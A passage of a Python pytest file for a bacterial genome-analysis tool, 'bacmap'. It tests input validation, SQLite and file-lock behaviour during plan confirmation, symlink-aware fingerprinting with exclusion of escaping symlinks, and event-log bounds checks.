        assert any("d4_leak:S1:" in p for p in res_container.details["problems"])

    # 5) Cyclic container fails closed without RecursionError
    cyc: dict[str, Any] = {}
    cyc["self"] = cyc
    res_cyc = gates.evaluate_baseline_release(
        {"strains": [_s09_valid_strain(cyclic=cyc)]}
    )
    assert res_cyc.verdict is GateVerdict.REJECT

    # 6) Non-finite floats and empty containers rejected by _non_empty_field
    res_nan = gates.evaluate_baseline_release(
        {
            "strains": [
                {
                    "strain_id": "S1",
                    "features": {
                        "species": "Salmonella",
                        "isolation_date": float("nan"),
                        "sample_source": [],
                        "province": {},
                    },
                }
            ]
        }
    )
    assert res_nan.verdict is GateVerdict.REJECT
    assert "isolation_date:S1" in res_nan.details["problems"]
    assert "sample_source:S1" in res_nan.details["problems"]
    assert "region:S1" in res_nan.details["problems"]


# ---------------------------------------------------------------------------
# W13-S09-3: plans.py lock hoisting, partial-submit persistence & flock confirm
# ---------------------------------------------------------------------------


def test_w13_s09_3_create_and_revise_do_not_hold_sqlite_write_lock_during_fingerprint(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    import bacmap.application.plans as plans_mod

    monkeypatch.setattr("bacmap.config.debug_mode", lambda *_a, **_kw: False)
    db = tmp_path / "tasks.sqlite"
    fdir = tmp_path / "fasta"
    fdir.mkdir()
    (fdir / "a.fna").write_text(">c\nACGT\n", encoding="utf-8")

    svc = PlanService(_s09_DummyEngine(), db)
    orig_fp = plans_mod.path_fingerprint

    def _run_concurrent_writer_during(action: Any) -> Any:
        in_fp = threading.Event()
        release_fp = threading.Event()
        writer_errors: list[str] = []

        def _hooked_fp(p: Path) -> str:
            in_fp.set()
            release_fp.wait(timeout=5.0)
            return orig_fp(p)

        monkeypatch.setattr(plans_mod, "path_fingerprint", _hooked_fp)
        out_box: list[Any] = []

        def _worker() -> None:
            out_box.append(action())

        th = threading.Thread(target=_worker)
        th.start()
        assert in_fp.wait(timeout=5.0)
        conn = sqlite3.connect(db, timeout=0.05, isolation_level=None)
        try:
            conn.execute("BEGIN IMMEDIATE")
            conn.execute("ROLLBACK")
        except sqlite3.OperationalError as exc:
            writer_errors.append(str(exc))
        finally:
            conn.close()
            release_fp.set()
            monkeypatch.setattr(plans_mod, "path_fingerprint", orig_fp)
            th.join(timeout=5.0)
        assert writer_errors == []
        return out_box[0]

    rec = _run_concurrent_writer_during(
        lambda: svc.create([AnalyzeParams(fasta_dir=str(fdir))], "v1", "alice")
    )
    assert rec.version == 1

    rec2 = _run_concurrent_writer_during(
        lambda: svc.revise(rec.plan_id, [AnalyzeParams(fasta_dir=str(fdir))], "v2", "alice")
    )
    assert rec2.version == 2


def test_w13_s09_3_partial_submit_persists_task_ids_and_flock_serializes_confirm(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr("bacmap.config.debug_mode", lambda *_a, **_kw: False)
    db = tmp_path / "tasks.sqlite"
    fdir = tmp_path / "fasta"
    fdir.mkdir()
    (fdir / "a.fna").write_text(">c\nACGT\n", encoding="utf-8")

    # 1) Task 0 succeeds, task 1 fails transiently -> task 0 persisted in plans.task_ids
    eng = _s09_DummyEngine(fail_on_call=1)
    svc = PlanService(eng, db)
    rec = svc.create(
        [AnalyzeParams(fasta_dir=str(fdir)), AnalyzeParams(samples=["S1"])],
        "two",
        "alice",
    )
    tid0 = str(plan_task_id(rec.plan_id, 1, 0))
    tid1 = str(plan_task_id(rec.plan_id, 1, 1))
    with pytest.raises(RuntimeError, match="transient"):
        svc.confirm(rec.plan_id, 1, rec.plan_hash, "cli:alice")

    mid = svc.get(rec.plan_id, 1)
    assert mid.state is PlanState.CONFIRMED
    assert mid.task_ids == [tid0]

    # Retry with unchanged inputs resumes from task 1 without duplicating task 0
    done = svc.confirm(rec.plan_id, 1, rec.plan_hash, "cli:alice")
    assert done.state is PlanState.SUBMITTED
    assert done.task_ids == [tid0, tid1]
    assert eng.submitted == [tid0, tid1]

    # 2) If inputs change after partial submit, Conflict is raised WITHOUT wiping task_ids
    eng2 = _s09_DummyEngine(fail_on_call=1)
    svc2 = PlanService(eng2, db)
    rec2 = svc2.create(
        [AnalyzeParams(fasta_dir=str(fdir)), AnalyzeParams(samples=["S2"])],
        "two-mutated",
        "alice",
    )
    tid2_0 = str(plan_task_id(rec2.plan_id, 1, 0))
    with pytest.raises(RuntimeError, match="transient"):
        svc2.confirm(rec2.plan_id, 1, rec2.plan_hash, "cli:alice")
    (fdir / "b.fna").write_text(">b\nGGGG\n", encoding="utf-8")
    with pytest.raises(Conflict, match="changed"):
        svc2.confirm(rec2.plan_id, 1, rec2.plan_hash, "cli:alice")
    preserved = svc2.get(rec2.plan_id, 1)
    assert preserved.task_ids == [tid2_0]

    # 3) Holding the cross-process flock causes a second confirm() to wait/conflict cleanly
    eng3 = _s09_DummyEngine()
    svc3 = PlanService(eng3, db)
    rec3 = svc3.create([AnalyzeParams(samples=["S3"])], "flock-test", "alice")
    lock_dir = db.parent / ".plan_confirm_locks"
    lock_dir.mkdir(parents=True, exist_ok=True)
    safe_key = hashlib.sha256(f"{rec3.plan_id}:1".encode()).hexdigest()[:24]
    lock_path = lock_dir / f"{safe_key}.lock"

    monkeypatch.setattr(
        svc3,
        "_wait_for_submission",
        lambda *_a, **_kw: (_ for _ in ()).throw(Conflict("locked by peer process")),
    )
    with lock_path.open("a+", encoding="utf-8") as fh:
        fcntl.flock(fh.fileno(), fcntl.LOCK_EX)
        try:
            with pytest.raises(Conflict, match="locked by peer process"):
                svc3.confirm(rec3.plan_id, 1, rec3.plan_hash, "cli:alice")
        finally:
            fcntl.flock(fh.fileno(), fcntl.LOCK_UN)
    assert eng3.submitted == []


# ---------------------------------------------------------------------------
# W13-S09-4: plans.py fingerprinting symlinks, cycles & pipeline/sheet confinement
# ---------------------------------------------------------------------------


def test_w13_s09_4_fingerprints_detect_symlink_subdir_swap_file_retarget_and_cycles(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr("bacmap.config.debug_mode", lambda *_a, **_kw: False)

    # 1) Regular directory keeps files-v1:sha256:... exact format
    plain = tmp_path / "plain"
    plain.mkdir()
    (plain / "x.fna").write_text(">x\nACGT\n", encoding="utf-8")
    plain_fp = directory_fingerprint(plain)
    st_x = (plain / "x.fna").stat()
    expected_plain = (
        "files-v1:sha256:"
        + hashlib.sha256(f"x.fna\0{st_x.st_size}\0{st_x.st_mtime_ns}\n".encode()).hexdigest()
    )
    assert plain_fp == expected_plain

    # 2) Swapping symlinked subdir or mutating a file inside it triggers Conflict on confirm
    batch_v1 = tmp_path / "batch_v1"
    batch_v1.mkdir()
    (batch_v1 / "s1.fna").write_text(">s1\nACGT\n", encoding="utf-8")
    batch_v2 = tmp_path / "batch_v2"
    batch_v2.mkdir()
    (batch_v2 / "s2.fna").write_text(">s2\nTTTTGGGG\n", encoding="utf-8")

    fasta_dir = tmp_path / "fasta_in"
    fasta_dir.mkdir()
    sublink = fasta_dir / "batch"
    sublink.symlink_to(batch_v1)

    eng = _s09_DummyEngine()
    svc = PlanService(eng, tmp_path / "tasks.sqlite")
    rec = svc.create([AnalyzeParams(fasta_dir=str(fasta_dir))], "sym", "alice")

    # Mutate file inside linked dir
    (batch_v1 / "s1.fna").write_text(">s1\nACGTACGT\n", encoding="utf-8")
    with pytest.raises(Conflict, match="changed"):
        svc.confirm(rec.plan_id, 1, rec.plan_hash, "cli:alice")

    # Swap symlinked directory entirely
    rec2 = svc.create([AnalyzeParams(fasta_dir=str(fasta_dir))], "sym2", "alice")
    sublink.unlink()
    sublink.symlink_to(batch_v2)
    with pytest.raises(Conflict, match="changed"):
        svc.confirm(rec2.plan_id, 1, rec2.plan_hash, "cli:alice")
    assert eng.submitted == []

    # 3) Symlink cycle raises ValidationFailed instead of infinite recursion
    cyc_dir = tmp_path / "cyc"
    cyc_dir.mkdir()
    (cyc_dir / "loop").symlink_to(cyc_dir)
    with pytest.raises(ValidationFailed, match="cycle"):
        directory_fingerprint(cyc_dir)

    # 4) Retargeting a single-file symlink with identical size & mtime changes path_fingerprint
    f1 = tmp_path / "f1.csv"
    f2 = tmp_path / "f2.csv"
    f1.write_text("AAAA\n", encoding="utf-8")
    f2.write_text("ZZZZ\n", encoding="utf-8")
    st1 = f1.stat()
    os.utime(f2, ns=(st1.st_atime_ns, st1.st_mtime_ns))
    link_f = tmp_path / "input.csv"
    link_f.symlink_to(f1)
    pf1 = path_fingerprint(link_f)
    link_f.unlink()
    link_f.symlink_to(f2)
    pf2 = path_fingerprint(link_f)
    assert pf1 != pf2

    # 5) Escaping pipeline YAML and sample-sheet symlinks are excluded
    home = tmp_path / "home"
    pipe_root = home / "config" / "pipelines"
    pipe_root.mkdir(parents=True)
    outside_yaml = tmp_path / "outside.yaml"
    outside_yaml.write_text("name: evil\n", encoding="utf-8")
    (pipe_root / "mycustom.yaml").symlink_to(outside_yaml)
    assert _custom_pipeline_paths(home, "mycustom") == []

    sheet_dir = home / "uploads" / "sample_sheets"
    sheet_dir.mkdir(parents=True)
    outside_sheet = tmp_path / "outside.xlsx"
    outside_sheet.write_bytes(b"PK\x03\x04")
    sheet_id = "a" * 32
    (sheet_dir / f"{sheet_id}.xlsx").symlink_to(outside_sheet)
    assert _analyze_input_paths(AnalyzeParams(sample_sheet_id=sheet_id), home) == []


# ---------------------------------------------------------------------------
# W13-S09-5: events.py allow_nan=False, int64/bool/prune bounds & RO reads
# ---------------------------------------------------------------------------


def test_w13_s09_5_event_log_rejects_nan_clamps_bounds_and_uses_ro_reads(
    tmp_path: Path,
) -> None:
    db = tmp_path / "tasks.sqlite"
    log = EventLog(db)

    # 1) NaN / Inf / -Inf payloads rejected before touching SQLite
    for bad in (
        {"x": float("nan")},
        {"x": float("inf")},
        {"x": float("-inf")},
    ):
        with pytest.raises(ValueError):
            log.append(EventType.TASK_STEP, task_id="t1", payload=bad)
    assert log.list() == []
    assert log.last_seq() == 0

    # 2) Valid event round-trips and produces strict RFC 8259 JSON
    seq = log.append(EventType.TASK_STEP, task_id="t1", payload={"pct": 42.5})
    assert seq == 1
    assert log.last_seq() == 1
    items = log.list()
    assert len(items) == 1
    assert json.dumps(items[0].model_dump(mode="json"), allow_nan=False)

    # 3) list() clamps int64 overflow / negative cursor and rejects bools
    assert log.list(after=1 << 64) == []
    assert len(log.list(after=-50)) == 1
    with pytest.raises(ValueError):
        log.list(after=True)
    with pytest.raises(ValueError):
        log.list(limit=True)

    # 4) prune() handles huge retention days without OverflowError and rejects bools/negatives
    assert log.prune(10**9) == 0
    assert log.last_seq() == 1
    with pytest.raises(ValueError):
        log.prune(True)
    with pytest.raises(ValueError):
        log.prune(-1)
    assert log.prune(0) == 1
    assert log.list() == []
